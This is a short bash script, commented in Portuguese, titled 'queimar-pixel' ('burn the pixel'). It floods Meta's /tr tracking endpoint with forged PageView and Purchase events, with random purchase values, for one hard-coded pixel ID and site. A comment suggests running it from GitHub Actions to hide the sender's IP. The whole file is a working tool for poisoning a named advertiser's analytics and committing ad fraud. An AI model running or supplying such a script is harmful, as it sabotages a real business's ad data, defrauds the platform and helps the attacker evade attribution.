#!/usr/bin/env bash
# Queima o pixel sem navegador — dispara direto no endpoint /tr da Meta.
# Não usa seu IP se rodar no GitHub Actions. Uso: ./queimar-pixel.sh [qtd]

PIXEL=1571663691648571
REF="https%3A%2F%2Fprojetosdrywall.vercel.app%2F"
N=${1:-200}

for i in $(seq "$N"); do
  TS=$(( $(date +%s) * 1000 + RANDOM ))
  EID="q${RANDOM}${i}$(date +%s)"
  VAL=$(python3 -c "import random;print(random.choice(['9.90','19.90','27.90','47.00','97.00','197.00','497.00','997.00']))")

  curl -s -o /dev/null \
    "https://www.facebook.com/tr/?id=$PIXEL&ev=PageView&dl=$REF&if=false&ts=$TS&sw=1920&sh=1080&v=2.9.0&r=stable&eid=$EID" &

  curl -s -o /dev/null \
    "https://www.facebook.com/tr/?id=$PIXEL&ev=Purchase&dl=$REF&if=false&ts=$TS&sw=1920&sh=1080&v=2.9.0&r=stable&cd%5Bvalue%5D=$VAL&cd%5Bcurrency%5D=BRL&eid=$EID-p" &

  if [ $((i % 20)) -eq 0 ]; then echo "  $i / $N"; wait; fi
done
wait
echo "fim: $N PageView + $N Purchase no pixel $PIXEL"
